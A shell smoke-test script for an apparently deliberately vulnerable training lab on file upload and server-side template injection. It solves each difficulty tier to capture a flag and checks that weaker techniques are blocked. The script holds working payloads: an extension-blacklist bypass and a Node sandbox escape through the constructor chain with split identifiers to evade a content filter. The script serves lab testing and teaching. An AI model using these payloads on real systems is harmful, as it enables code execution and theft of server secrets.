# Smoke test for lab 12 — Unrestricted File Upload / SSTI. Sourced by labs/smoke-test.sh.
#
# Snapline renders uploaded report TEMPLATES (`${…}` expressions) server-side, so an uploaded
# template is code — Server-Side Template Injection. The flag is the server's FLAG env, readable
# by any expression the server evaluates. Sign in as the demo analyst, then upload a template
# that beats the tier's validation and evaluates process.env.FLAG. low/medium/high must capture
# the flag; impossible must capture nothing.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (no flag).
#   medium: the low technique in a plain .js template hits the extension blacklist → no flag.
#   high:   the medium technique (literal process/constructor in the expression) is caught by
#           the content inspector → no flag.
SMOKE_NEG="medium high"

JAR="/tmp/zaplab12_jar_$$"
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

# Log in as the throwaway demo analyst; store the session cookie in $JAR.
_login_demo() { # base_url
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}

# Upload a report template (filename + body), echo the server response. Uses a RAW-body upload
# (the endpoint accepts the body as the file, name via ?filename=) — equivalent to a multipart
# form post but works with every curl. Burp/browser can use multipart instead.
_upload() { # base_url filename content
  local B="$1" fname="$2" body="$3" tmp
  tmp="$(mktemp)"
  printf '%s' "$body" > "$tmp"
  curl -s -b "$JAR" -H 'content-type: application/octet-stream' \
    --data-binary "@${tmp}" "$B/api/upload?filename=${fname}"
  rm -f "$tmp"
}

smoke_solve() { # base_url level
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    low)
      # No restriction — a template expression is evaluated with full scope.
      _upload "$B" 'report.tmpl' '${process.env.FLAG}' | _flag ;;
    medium)
      # Extension blacklist misses mixed case — same payload as .TMPL slips through.
      _upload "$B" 'report.TMPL' '${process.env.FLAG}' | _flag ;;
    high|impossible)
      # Content filter + vm sandbox: build the identifiers by concatenation (beats the substring
      # denylist) and escape via the leaked host object's constructor chain. (At impossible the
      # expression is a data-path lookup only, so this evaluates to nothing — no flag.)
      _upload "$B" 'report.txt' "\${data['con'+'structor']['con'+'structor']('return this.pro'+'cess.env.FLAG')()}" | _flag ;;
  esac
}

smoke_block() { # base_url level  — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    medium)
      # low technique in a plain lowercase .js template → extension blacklist rejects it → no flag.
      _upload "$B" 'report.js' '${process.env.FLAG}' | _flag ;;
    high)
      # medium technique: literal identifiers in the expression → content inspection → no flag.
      _upload "$B" 'report.txt' '${data.constructor.constructor("return process.env.FLAG")()}' | _flag ;;
  esac
}
